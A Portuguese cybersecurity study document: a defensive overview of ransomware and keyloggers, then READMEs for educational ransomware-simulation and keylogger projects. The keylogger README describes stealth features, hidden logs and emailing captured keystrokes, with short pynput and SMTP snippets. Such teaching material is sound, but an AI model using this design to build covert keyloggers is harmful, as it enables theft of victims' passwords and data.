# Análise e Mitigação de Ransomware e Keylogger
##Introdução
A cibersegurança é um campo em constante evolução, e a compreensão das ameaças mais prevalentes é fundamental para a proteção de indivíduos e organizações. Este documento técnico aborda dois tipos de malware particularmente insidiosos: ransomware e keylogger. Serão detalhados seus mecanismos de funcionamento, os vetores de ataque comuns que os cibercriminosos utilizam para infectar sistemas, os impactos devastadores que podem causar a usuários e empresas, e, crucialmente, as estratégias e ferramentas de mitigação para se defender contra essas ameaças.

## Ransomware 
Ransomware é um tipo de software malicioso (malware) que criptografa os dados da vítima ou bloqueia o acesso ao dispositivo, tornando-os inacessíveis. Os atacantes então exigem um pagamento (resgate), geralmente em criptomoedas, para restaurar o acesso aos dados ou ao sistema. Caso o resgate não seja pago, os dados podem ser permanentemente perdidos, destruídos ou até mesmo publicados (dupla extorsão).

### Como funciona:
1.	Infecção: O ransomware pode infectar um sistema de diversas maneiras, como e-mails de phishing, downloads maliciosos, exploração de vulnerabilidades de software ou acesso a redes comprometidas.
2.	Execução: Uma vez no sistema, o ransomware se executa e começa a criptografar arquivos ou bloquear o acesso ao sistema operacional.
3.	Demanda de Resgate: Após a criptografia, uma mensagem é exibida na tela da vítima, informando sobre o ataque e exigindo o pagamento de um resgate em um prazo determinado, geralmente em criptomoedas para dificultar o rastreamento.
4.	Dupla Extorsão: Em muitos ataques recentes, além de criptografar os dados, os cibercriminosos também roubam informações confidenciais antes da criptografia. Se o resgate não for pago, eles ameaçam publicar esses dados em fóruns públicos ou na dark web.

### Vetores de Ataque Comuns
Os cibercriminosos empregam diversas táticas para implantar ransomware, sendo as mais prevalentes o phishing e a engenharia social, que induzem o usuário a clicar em links maliciosos, baixar anexos infectados ou fornecer credenciais. Esta é uma das formas mais comuns de infecção. Além disso, a exploração de vulnerabilidades de software em sistemas operacionais, aplicativos ou softwares de rede permite a injeção do ransomware sem a interação direta do usuário. O Protocolo de Área de Trabalho Remota (RDP) e o abuso de credenciais também são vetores significativos, onde credenciais fracas ou comprometidas são exploradas para obter acesso inicial a redes corporativas. Outras formas incluem downloads maliciosos (drive-by downloads), onde a visita a sites comprometidos pode automaticamente baixar e executar o malware, e o malvertising, que utiliza anúncios online maliciosos para redirecionar usuários a sites infectados ou iniciar downloads de malware.

### Impactos para Usuários e Empresas
Os ataques de ransomware podem ter consequências devastadoras. A perda de dados e acesso é imediata, com a criptografia de arquivos tornando-os inacessíveis, podendo levar à perda permanente se não houver backups adequados. Empresas enfrentam interrupção operacional, com suas atividades paralisadas por dias ou semanas, resultando em perda de produtividade e receita. Os custos financeiros são elevados, englobando o pagamento do resgate (que não garante a recuperação dos dados), custos de recuperação de sistemas, restauração de backups, investigação forense e possíveis multas regulatórias. Há também um significativo dano à reputação, pois a publicidade negativa de um ataque pode corroer a confiança de clientes e parceiros. A exposição de dados confidenciais, através da dupla extorsão, adiciona uma camada de risco de violação de privacidade, enquanto o estresse psicológico afeta indivíduos pela perda de dados pessoais e a sensação de invasão.

### Estratégias de Mitigação de Ransomware
A mitigação eficaz contra ransomware envolve uma abordagem em camadas, combinando tecnologia, processos e conscientização. As principais estratégias incluem a implementação de backups regulares e seguros, garantindo que as cópias de segurança sejam armazenadas offline ou em locais isolados para permitir a recuperação dos dados sem a necessidade de pagar o resgate. A conscientização e o treinamento de usuários são cruciais, educando os funcionários sobre os riscos de phishing e engenharia social. É fundamental manter a manutenção e atualização de software em dia, aplicando patches de segurança para corrigir vulnerabilidades. A segurança de endpoint e rede deve ser reforçada com firewalls, sistemas de prevenção de intrusões (IPS) e soluções de proteção de endpoint (EPP/EDR) para monitorar e controlar o tráfego e detectar atividades maliciosas. A implementação do controle de acesso e privilégios mínimos limita o potencial de propagação de um ataque, enquanto a segmentação de rede ajuda a conter o malware. O monitoramento e detecção de ameaças em tempo real, utilizando ferramentas SIEM, e o desenvolvimento de um plano de resposta a incidentes são essenciais para uma reação rápida e eficaz. Adicionalmente, a proteção de acesso remoto com autenticação multifator (MFA) e VPNs, e a ativação de recursos como o Acesso Controlado a Pastas no Windows, contribuem significativamente para a defesa contra ransomware.

### Ferramentas de Mitigação de Ransomware
Para complementar as estratégias de mitigação, diversas ferramentas e soluções tecnológicas são essenciais. Softwares Antivírus e Anti-Malware com Proteção Anti-Ransomware, como Kaspersky Anti-Ransomware Tool, Malwarebytes Premium, Avast e Trend Micro, oferecem detecção comportamental e proteção em tempo real, além de, em muitos casos, ferramentas de descriptografia para variantes conhecidas. Soluções de Backup e Recuperação de Dados, como Veeam, Rubrik, Acronis True Image e NAKIVO, são cruciais para garantir a recuperação rápida, especialmente com a capacidade de criar backups imutáveis. Sistemas de Detecção e Resposta de Endpoint (EDR) monitoram continuamente a atividade dos endpoints para detectar e responder a ameaças avançadas. Firewalls de Próxima Geração (NGFW) atuam como barreiras de segurança na rede, inspecionando e bloqueando tráfego malicioso. Soluções de Gerenciamento de Identidade e Acesso (IAM) com MFA implementam controle de acesso rigoroso e autenticação multifator. Plataformas de Proteção de E-mail filtram e-mails de phishing e anexos maliciosos, e Ferramentas de Gerenciamento de Vulnerabilidades e Patches auxiliam na correção de falhas de segurança.

***
## Keylogger
Keylogger (ou registrador de teclado) é um tipo de software ou hardware malicioso que registra secretamente todas as teclas digitadas em um computador ou dispositivo móvel. O objetivo principal é capturar informações sensíveis, como senhas, números de cartão de crédito, conversas privadas e outros dados confidenciais, sem o conhecimento da vítima.

### Como funciona:
Keyloggers podem ser implementados de duas formas principais:
1.	Baseado em Software: É o tipo mais comum. O keylogger é instalado no sistema da vítima como um programa malicioso. Ele pode se disfarçar como um software legítimo ou ser parte de um pacote de malware maior. Uma vez instalado, ele monitora e registra cada tecla pressionada, salvando essas informações em um arquivo oculto ou enviando-as periodicamente para um servidor controlado pelo atacante.
2.	Baseado em Hardware: Menos comum para ataques em massa, mas mais difícil de detectar. Consiste em um pequeno dispositivo físico conectado entre o teclado e o computador, ou integrado ao próprio teclado. Ele intercepta os sinais do teclado antes que cheguem ao sistema operacional.

### Vetores de Ataque Comuns
Keyloggers são distribuídos através de métodos semelhantes aos de outros malwares. O phishing e e-mails maliciosos, com anexos infectados ou links para sites que hospedam o keylogger, são meios comuns de infecção. Downloads de software comprometido de fontes não oficiais ou programas piratas também podem conter keyloggers embutidos. A exploração de vulnerabilidades em sistemas operacionais, navegadores ou outros softwares permite a instalação silenciosa. Em casos menos frequentes, um keylogger de hardware pode ser instalado fisicamente em um computador. Por fim, a engenharia social manipula usuários para que instalem o keylogger, acreditando ser um software legítimo ou uma atualização necessária.

### Impactos para Usuários e Empresas
Os keyloggers representam uma ameaça direta à privacidade e segurança de informações. O principal impacto é o roubo de credenciais, como senhas de e-mail, redes sociais e bancos online, levando a acessos não autorizados e roubo de contas. Isso pode resultar em fraude financeira, com o roubo de informações de cartão de crédito e dados bancários. A coleta de informações pessoais pode ser usada para roubo de identidade, causando sérios problemas financeiros e legais. Em ambientes corporativos, keyloggers facilitam a espionagem corporativa, com o roubo de segredos comerciais e informações confidenciais, comprometendo a segurança da informação da empresa. O comprometimento de comunicações e o acesso a sistemas restritos também são riscos significativos, onde o roubo de credenciais de funcionários pode conceder aos atacantes acesso a sistemas internos críticos, comprometendo a segurança da informação e a integridade dos dados.

### Estratégias de Mitigação de Keylogger
Proteger-se contra keyloggers exige vigilância e a implementação de boas práticas de segurança cibernética. É fundamental utilizar software antivírus e anti-malware robustos e atualizados, que são capazes de detectar e remover keyloggers baseados em software. A atualização regular de sistemas e aplicativos é crucial para corrigir vulnerabilidades que poderiam ser exploradas para instalar keyloggers. Um firewall configurado e ativo deve monitorar e controlar o tráfego de rede, impedindo a exfiltração de dados por keyloggers. A adoção de gerenciadores de senhas confiáveis pode reduzir a necessidade de digitar credenciais, mitigando o risco de captura. A autenticação multifator (MFA) adiciona uma camada extra de segurança, mesmo que uma senha seja comprometida. Em cenários de alto risco, como transações bancárias online, o uso de teclados virtuais/on-screen keyboards impede a captura de teclas por keyloggers de software. Além disso, é essencial ter cuidado com phishing e downloads suspeitos, evitando e-mails, mensagens e softwares de fontes não confiáveis. O monitoramento do comportamento do sistema para identificar lentidão, atividade de rede incomum ou tentativas de login suspeitas pode indicar a presença de um keylogger. Por fim, a auditoria de acesso físico é importante para prevenir a instalação de keyloggers de hardware, especialmente em ambientes corporativos.

### Ferramentas de Mitigação de Keylogger
Para combater keyloggers, as seguintes ferramentas e abordagens são recomendadas. Softwares Antivírus e Anti-Malware abrangentes, como TotalAV, Avast Free Antivirus, Malwarebytes e Kaspersky, oferecem detecção e remoção de keyloggers por meio de varreduras e monitoramento em tempo real. Existem também Anti-Keyloggers Dedicados, como Ghostpress, SpyShelter Free Anti-Keylogger, Zemana AntiLogger e Oxynger KeyShield, que empregam técnicas avançadas para proteger as entradas do teclado. O uso de Teclados Virtuais (On-screen Keyboards), disponíveis em sistemas operacionais e navegadores, impede que keyloggers baseados em software capturem as teclas físicas. Gerenciadores de Senhas, como Keeper Security, preenchem automaticamente as credenciais, reduzindo a exposição. Sistemas de Detecção e Resposta de Endpoint (EDR) monitoram comportamentos suspeitos que podem indicar a presença de um keylogger. Um Firewall bem configurado pode bloquear a comunicação de keyloggers com servidores externos, e Softwares de Monitoramento de Rede ajudam a identificar tráfego incomum gerado por keyloggers.

### Conclusão
Ransomware e keyloggers representam ameaças significativas no cenário atual da cibersegurança, capazes de causar perdas financeiras, operacionais e de reputação tanto para indivíduos quanto para empresas. A proteção eficaz contra esses malwares exige uma abordagem proativa e multifacetada, que combine tecnologia de ponta, como softwares antivírus, soluções de backup imutáveis, EDRs e firewalls, com a educação contínua dos usuários e a implementação de políticas de segurança robustas. A vigilância constante, a atualização de sistemas e a adoção de práticas como a autenticação multifator e o uso de gerenciadores de senhas são pilares essenciais para construir uma defesa resiliente contra esses ataques cibernéticos. A cibersegurança não é apenas uma questão tecnológica, mas também uma responsabilidade compartilhada que exige conscientização e ação contínua de todos os envolvidos.




# Projeto Educacional de Simulação de Ataque de Ransomware em Python



## Visão Geral

Este projeto educacional tem como objetivo simular o comportamento de um ransomware em um ambiente controlado, utilizando scripts Python. Ele permite entender como um ataque de ransomware funciona, desde a criptografia de arquivos até a exigência de resgate, e como reverter a criptografia (neste ambiente simulado). Além disso, o projeto inclui uma documentação abrangente sobre medidas de prevenção e defesa contra ransomware.

**Atenção:** Este projeto é estritamente para fins educacionais e deve ser executado apenas em ambientes controlados e isolados. A execução em sistemas de produção ou com arquivos reais pode resultar em perda permanente de dados.

## Conteúdo do Repositório

*   `Ransomware.py`: Script Python que simula a criptografia de arquivos de texto (`.txt`) em um diretório específico.
*   `Descriptografar.py`: Script Python que simula a descriptografia dos arquivos criptografados pelo `Ransomware.py`, utilizando a chave gerada.
*   `Teste_arquivos/`: Pasta contendo arquivos de texto de exemplo (`senhas.txt`, `Dados_sensiveis.txt`) que serão usados para a simulação.
*   `chave.key`: Arquivo gerado pelo `Ransomware.py` que armazena a chave de criptografia. Essencial para a descriptografia.
*   `LEIA ISSO.txt`: Arquivo gerado pelo `Ransomware.py` que contém a mensagem de "resgate" após a criptografia.
*   `Medidas_de_Defesa_Ransomware.md`: Documento detalhando as medidas de prevenção e defesa contra ransomware.

## Como Usar

### Pré-requisitos

*   Python 3.x instalado.
*   Biblioteca `cryptography` instalada (`pip install cryptography`).

### Passos para Simulação

1.  **Clone o repositório:**
    ```bash
    git clone <URL_DO_REPOSITORIO>
    cd Malware
    ```

2.  **Crie os arquivos de teste (se ainda não existirem):**
    Certifique-se de que a pasta `Teste_arquivos` e os arquivos `senhas.txt` e `Dados_sensiveis.txt` estejam presentes, conforme a estrutura:
    ```
    Malware/
    ├── Teste_arquivos/
    │   ├── senhas.txt
    │   └── Dados_sensiveis.txt
    ├── Ransomware.py
    ├── Descriptografar.py
    └── Medidas_de_Defesa_Ransomware.md
    ```

3.  **Execute o script de Ransomware:**
    Este script irá gerar uma chave de criptografia (`chave.key`), criptografar os arquivos `.txt` dentro de `Teste_arquivos/` e criar a mensagem de resgate (`LEIA ISSO.txt`).
    ```bash
    python3 Ransomware.py
    ```
    Verifique o conteúdo dos arquivos em `Teste_arquivos/` e o arquivo `LEIA ISSO.txt`.

4.  **Execute o script de Descriptografia:**
    Este script utilizará a `chave.key` gerada para descriptografar os arquivos em `Teste_arquivos/`, restaurando seu conteúdo original.
    ```bash
    python3 Descriptografar.py
    ```
    Verifique novamente o conteúdo dos arquivos em `Teste_arquivos/` para confirmar a descriptografia.

## Reflexão sobre Defesa

O documento `Medidas_de_Defesa_Ransomware.md` detalha as principais estratégias para proteger-se contra ataques de ransomware, incluindo:

*   **Antivírus e EDR:** Soluções para detecção e resposta a ameaças.
*   **Firewall:** Barreiras de rede para controlar o tráfego.
*   **Sandboxing:** Ambientes isolados para análise segura de arquivos suspeitos.
*   **Conscientização do Usuário:** Treinamento para identificar e evitar táticas de engenharia social.
*   **Outras Medidas Essenciais:** Backups imutáveis, atualizações de software, princípio do menor privilégio e MFA.

## Contribuição

Sinta-se à vontade para contribuir com melhorias, correções ou sugestões. Abra uma issue ou envie um pull request.



## Licença

Este projeto está licenciado sob a licença MIT. Veja o arquivo `LICENSE` para mais detalhes. (Nota: O arquivo LICENSE não está incluído neste exemplo, mas é uma boa prática adicioná-lo.)

********
********
# Projeto Educacional de Simulação de Ataque Keylogger em Python

## Visão Geral

Este projeto apresenta uma implementação educacional de um keylogger em Python, desenvolvido em um **ambiente controlado de estudo** para fins de aprendizado em cibersegurança. O projeto demonstra como keyloggers funcionam, implementa técnicas de captura de teclas, ocultação e envio remoto de dados, além de documentar medidas de defesa contra essas ameaças.

** AVISO IMPORTANTE**: Este projeto é exclusivamente para fins educacionais em ambientes controlados. O uso de keyloggers em sistemas sem autorização explícita é **ILEGAL** na maioria das jurisdições.

---

##  Objetivos do Projeto

- Compreender o funcionamento técnico de keyloggers
- Implementar captura de teclas usando a biblioteca `pynput`
- Desenvolver técnicas de ocultação e furtividade
- Implementar envio automático de dados por e-mail
- Documentar medidas de defesa e prevenção
- Aprender sobre segurança defensiva em cibersegurança

---

##  Estrutura do Projeto

```
Keylogger/
├── Keylogger.py                    # Script básico de captura de teclas
├── Keylogger_Furtivo.py            # Script com técnicas de ocultação
├── Keylogger_Email.py              # Script com envio por e-mail
├── Medidas_de_Defesa_Keylogger.md  # Documentação de defesa
├── README.md                        # Este arquivo
├── Teste_ambiente/                 # Pasta para testes
├── log.txt                         # Arquivo de log de exemplo
└── teste_demo.txt                  # Arquivo de demonstração
```

---

##  Requisitos do Sistema

### Dependências de Software

- **Python 3.7+**: Linguagem de programação
- **pip**: Gerenciador de pacotes Python
- **pynput**: Biblioteca para captura de teclado
- **secure-smtplib**: Biblioteca para envio seguro de e-mail

### Sistemas Operacionais Suportados

-  Windows 10/11
-  Linux (Ubuntu, Debian, Fedora, etc.)
-  macOS

### Requisitos de Hardware

- Mínimo: 512 MB de RAM
- Processador: Qualquer processador moderno
- Espaço em disco: 50 MB

---

##  Instalação

### 1. Clonar o Repositório

```bash
git clone https://github.com/seu_usuario/Keylogger.git
cd Keylogger
```

### 2. Criar Ambiente Virtual (Recomendado)

```bash
# Windows
python -m venv venv
venv\Scripts\activate

# Linux/macOS
python3 -m venv venv
source venv/bin/activate
```

### 3. Instalar Dependências

```bash
pip install -r requirements.txt
```

Ou instale manualmente:

```bash
pip install pynput secure-smtplib
```

### 4. Verificar Instalação

```bash
python -c "import pynput; print('pynput instalado com sucesso')"
```

---

##  Como Usar

### Script 1: Keylogger Básico

O script `Keylogger.py` implementa a captura básica de teclas e as salva em um arquivo de log.

**Uso:**

```bash
python Keylogger.py
```

**Funcionalidades:**

- Captura todas as teclas pressionadas
- Registra em arquivo `log.txt`
- Ignora teclas modificadoras (Shift, Ctrl, Alt)
- Registra teclas especiais (Enter, Tab, Backspace, Esc)
- Parada com Ctrl+C

**Exemplo de Saída:**

```
[*] Keylogger iniciado...
[*] Registrando teclas em: Keylogger/log.txt
[*] Pressione Ctrl+C para parar

usuario123 [SPACE] senha_secreta [ENTER]
```

### Script 2: Keylogger Furtivo

O script `Keylogger_Furtivo.py` implementa técnicas de ocultação e execução em background.

**Uso:**

```bash
python Keylogger_Furtivo.py
```

**Funcionalidades:**

- Ocultação de console (Windows)
- Execução em thread de background
- Envio periódico de dados (simulado)
- Arquivo de log oculto (Windows)
- Técnicas de persistência (documentadas)

**Técnicas Implementadas:**

- Minimização de janela do console
- Execução em thread daemon
- Arquivo de log com atributo oculto
- Simulação de envio remoto periódico

### Script 3: Keylogger com Envio por E-mail

O script `Keylogger_Email.py` implementa captura de teclas com envio automático por e-mail.

**Configuração:**

Edite o arquivo `Keylogger_Email.py` e configure as credenciais:

```python
EMAIL_ORIGEM = "seu_email@gmail.com"
SENHA_EMAIL = "sua_senha_app"
EMAIL_DESTINO = "destino@gmail.com"
```

**Para Gmail:**

1. Ativar autenticação de dois fatores
2. Gerar senha de app: https://support.google.com/accounts/answer/185833
3. Usar a senha de app no script

**Uso:**

```bash
python Keylogger_Email.py
```

**Funcionalidades:**

- Captura de teclas contínua
- Envio automático por e-mail a cada 60 segundos
- Formatação HTML das mensagens
- Tratamento de erros de conexão
- Envio de dados restantes ao finalizar

**Exemplo de E-mail Enviado:**

```
Assunto: Dados Capturados - 2025-10-22 14:30:45

Dados Capturados pelo Keylogger
Data/Hora: 2025-10-22 14:30:45
Quantidade de Teclas: 245

Conteúdo Capturado:
usuario123
senha_secreta
Email: usuario@empresa.com
...
```

---

##  Arquivos de Log

Os scripts geram arquivos de log contendo as teclas capturadas:

| Arquivo | Script | Conteúdo |
|---------|--------|----------|
| `log.txt` | Keylogger.py | Teclas capturadas básicas |
| `log_furtivo.txt` | Keylogger_Furtivo.py | Teclas capturadas furtivas |
| `log_email.txt` | Keylogger_Email.py | Teclas capturadas com e-mail |

**Formato do Log:**

```
=== KEYLOGGER - Iniciado em 2025-10-22 14:30:45.123456 ===
usuario123
senha_secreta
Email: usuario@empresa.com
Telefone: (11) 98765-4321
```

---

##  Medidas de Defesa

Para informações detalhadas sobre como se defender contra keyloggers, consulte o arquivo `Medidas_de_Defesa_Keylogger.md`.

### Resumo das Defesas

| Camada | Medida | Descrição |
|--------|--------|-----------|
| **Prevenção** | Antivírus | Detecta keyloggers conhecidos |
| **Prevenção** | Firewall | Bloqueia comunicações suspeitas |
| **Detecção** | EDR | Monitora comportamento anômalo |
| **Resposta** | Isolamento | Desconecta sistema da rede |
| **Recuperação** | Backups | Restaura dados não comprometidos |

### Boas Práticas

-  Manter antivírus e firewall ativados
-  Instalar atualizações de segurança regularmente
-  Usar senhas fortes e únicas
-  Ativar autenticação multifator
-  Desconfiar de e-mails suspeitos
-  Usar teclado virtual para dados sensíveis
-  Monitorar atividade de rede

---

##  Análise Técnica

### Funcionamento do Keylogger

```
┌─────────────────────────────────────────────────┐
│  1. Listener de Teclado (pynput)               │
│     - Monitora eventos de teclado              │
│     - Captura cada tecla pressionada           │
└─────────────────────────────────────────────────┘
                        ↓
┌─────────────────────────────────────────────────┐
│  2. Processamento de Tecla                     │
│     - Identifica tipo de tecla                 │
│     - Filtra teclas modificadoras              │
│     - Formata teclas especiais                 │
└─────────────────────────────────────────────────┘
                        ↓
┌─────────────────────────────────────────────────┐
│  3. Armazenamento                              │
│     - Escreve em arquivo local                 │
│     - Ou envia para servidor remoto            │
└─────────────────────────────────────────────────┘
```

### Bibliotecas Utilizadas

**pynput**

A biblioteca `pynput` fornece controle de mouse e teclado em Python. Funciona em Windows, Linux e macOS.

```python
from pynput import keyboard

def on_press(key):
    print(f'Tecla pressionada: {key}')

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

**secure-smtplib**

Extensão segura da biblioteca `smtplib` para envio de e-mails com suporte a TLS/SSL.

```python
import smtplib

server = smtplib.SMTP('smtp.gmail.com', 587)
server.starttls()
server.login(email, senha)
server.send_message(msg)
```

---

##  Testes e Validação

### Teste 1: Captura Básica

```bash
python Keylogger.py
# Digite: "teste123"
# Verifique log.txt
```

**Resultado Esperado:**

```
teste123
```

### Teste 2: Teclas Especiais

```bash
python Keylogger.py
# Digite: "senha" + Enter + Tab
# Verifique log.txt
```

**Resultado Esperado:**

```
senha
 [ENTER] 
 [TAB] 
```

### Teste 3: Envio por E-mail

```bash
python Keylogger_Email.py
# Digite algumas teclas
# Aguarde 60 segundos
# Verifique e-mail de destino
```

**Resultado Esperado:**

E-mail recebido com os dados capturados.

---

##  Recursos Educacionais

### Conceitos Relacionados

- **Keyloggers**: Ferramentas que capturam entrada de teclado
- **Spyware**: Software que monitora atividade do usuário
- **Malware**: Software malicioso com múltiplas funcionalidades
- **Engenharia Social**: Técnicas para enganar usuários
- **Defesa em Profundidade**: Múltiplas camadas de segurança

### Leitura Recomendada

- [NIST Cybersecurity Framework](https://www.nist.gov/cyberframework)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [Microsoft Security Best Practices](https://docs.microsoft.com/en-us/security/)
- [Linux Security Hardening](https://access.redhat.com/documentation/en-us/red_hat_enterprise_linux/8/html/configuring_basic_system_settings/using-selinux_configuring-basic-system-settings)

---

##  Considerações Legais e Éticas

### Aviso Legal

Este projeto é fornecido **exclusivamente para fins educacionais** em ambientes controlados. O desenvolvedor e os contribuidores **não são responsáveis** pelo uso indevido deste código.

**É ILEGAL:**

-  Usar keyloggers em sistemas sem autorização explícita
-  Capturar dados pessoais ou financeiros de terceiros
-  Violar privacidade de outras pessoas
-  Usar para fins criminosos

**Uso Permitido:**

-  Pesquisa em ambientes controlados
-  Educação em cibersegurança
-  Testes de segurança com permissão
-  Análise forense autorizada

### Conformidade

Este projeto respeita as seguintes regulamentações:

- **GDPR**: Proteção de dados pessoais
- **LGPD**: Lei Geral de Proteção de Dados (Brasil)
- **HIPAA**: Proteção de dados de saúde
- **PCI DSS**: Proteção de dados de cartão

---

##  Contribuindo

Contribuições são bem-vindas! Para contribuir:

1. Faça um fork do repositório
2. Crie uma branch para sua feature (`git checkout -b feature/AmazingFeature`)
3. Commit suas mudanças (`git commit -m 'Add some AmazingFeature'`)
4. Push para a branch (`git push origin feature/AmazingFeature`)
5. Abra um Pull Request

---

##  Licença

Este projeto está licenciado sob a Licença MIT - veja o arquivo `LICENSE` para detalhes.

---

##  Autor

**Seu Nome** - Projeto de Cibersegurança Educacional

---

##  Links Úteis

- [Documentação do pynput](https://pynput.readthedocs.io/)
- [Documentação do smtplib](https://docs.python.org/3/library/smtplib.html)
- [GitHub do Projeto](https://github.com/seu_usuario/Keylogger)
- [Issues e Discussões](https://github.com/seu_usuario/Keylogger/issues)

---

##  Suporte

Para dúvidas ou problemas:

1. Verifique a seção de [Issues](https://github.com/seu_usuario/Keylogger/issues)
2. Consulte a documentação em `Medidas_de_Defesa_Keylogger.md`
3. Abra uma nova issue com descrição detalhada

---

##  Conclusão

Este projeto fornece uma compreensão prática de como keyloggers funcionam e como se defender contra eles. A educação em cibersegurança é fundamental para criar um ambiente digital mais seguro. Use este conhecimento de forma responsável e ética.

**Lembre-se: Com grande poder vem grande responsabilidade!**

---

*Última atualização: 22 de outubro de 2025*




